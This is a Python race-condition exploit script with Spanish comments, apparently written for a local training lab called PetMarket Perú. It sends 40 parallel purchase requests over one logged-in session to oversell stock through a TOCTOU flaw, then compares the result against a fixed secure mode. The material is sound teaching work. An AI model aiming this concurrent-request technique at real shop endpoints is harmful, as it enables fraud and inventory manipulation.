"""
race_test.py - Script de explotación para el laboratorio PetMarket Perú
========================================================================
Dispara múltiples peticiones POST /buy/<product_id> EN PARALELO usando la
MISMA sesión autenticada, para ganar la ventana de carrera (race window)
entre el SELECT y el UPDATE del stock (CWE-362 / TOCTOU).

Requisitos:
    pip install requests

Uso:
    1. Levanta la app: python app.py   (modo VULNERABLE, SECURE_MODE=0)
    2. Anota el ID de un producto con poco stock, ej. "Arena Sanitaria 10kg"
       (id=3, stock=30 según los datos sintéticos).
    3. Ejecuta:  python race_test.py
    4. Revisa el stock del producto en /products ANTES y DESPUÉS: si el
       número de compras "exitosas" x cantidad > stock inicial, o si el
       stock queda en negativo, la condición de carrera fue explotada.

    Repite el mismo experimento con SECURE_MODE=1 -> el UPDATE atómico
    debe rechazar las compras que excedan el stock real (rowcount=0),
    sin importar cuántas peticiones concurrentes se disparen.
"""

import requests
import threading

BASE_URL = "http://127.0.0.1:5000"

# --- Credenciales de prueba (datos sintéticos del laboratorio) ---
USERNAME = "ana"
PASSWORD = "Ana123!"

# --- Producto a atacar y parámetros de la carrera ---
PRODUCT_ID = 3          # "Arena Sanitaria 10kg", stock inicial = 30
QUANTITY_PER_REQUEST = 1
NUM_CONCURRENT_REQUESTS = 40   # > stock inicial, para forzar overselling


def login(session: requests.Session) -> None:
    resp = session.post(
        f"{BASE_URL}/login",
        data={"username": USERNAME, "password": PASSWORD},
        allow_redirects=True,
    )
    if "Credenciales inválidas" in resp.text:
        raise RuntimeError("Login falló. Revisa usuario/contraseña o que la app esté corriendo.")


def buy_once(session: requests.Session, results: list, idx: int) -> None:
    # allow_redirects=False: leemos el resultado directo de ESTA petición
    # (header X-Purchase-Result), sin seguir la redirección a /products.
    # Esto evita depender del mensaje flash, que vive en la cookie de sesión
    # compartida entre los 40 hilos y puede perderse por su propia carrera
    # de concurrencia (un hilo pisa el flash de otro) — un problema distinto
    # al de la atomicidad del stock, que es lo que queremos medir aquí.
    resp = session.post(
        f"{BASE_URL}/buy/{PRODUCT_ID}",
        data={"quantity": QUANTITY_PER_REQUEST},
        allow_redirects=False,
    )
    ok = resp.headers.get("X-Purchase-Result") == "ok"
    results[idx] = ok


def main():
    session = requests.Session()
    login(session)
    print(f"[*] Sesión iniciada como '{USERNAME}'. Lanzando {NUM_CONCURRENT_REQUESTS} "
          f"compras concurrentes del producto id={PRODUCT_ID}...")

    results = [None] * NUM_CONCURRENT_REQUESTS
    threads = []

    for i in range(NUM_CONCURRENT_REQUESTS):
        # Todos los hilos comparten la MISMA sesión (misma cookie), para que
        # el servidor los trate como el mismo usuario comprando en paralelo.
        t = threading.Thread(target=buy_once, args=(session, results, i))
        threads.append(t)

    # Se lanzan lo más "juntos" posible para maximizar la probabilidad de
    # colisión dentro de la ventana de carrera.
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    exitosas = sum(1 for r in results if r)
    fallidas = sum(1 for r in results if r is False)

    print(f"[*] Compras reportadas como exitosas: {exitosas}")
    print(f"[*] Compras rechazadas (sin stock):   {fallidas}")
    print(f"[*] Unidades supuestamente vendidas:  {exitosas * QUANTITY_PER_REQUEST}")
    print("[*] Ahora revisa el stock real en /products y compáralo con el "
          "stock inicial menos las unidades vendidas. Si no coincide (o "
          "quedó negativo), la condición de carrera fue explotada.")


if __name__ == "__main__":
    main()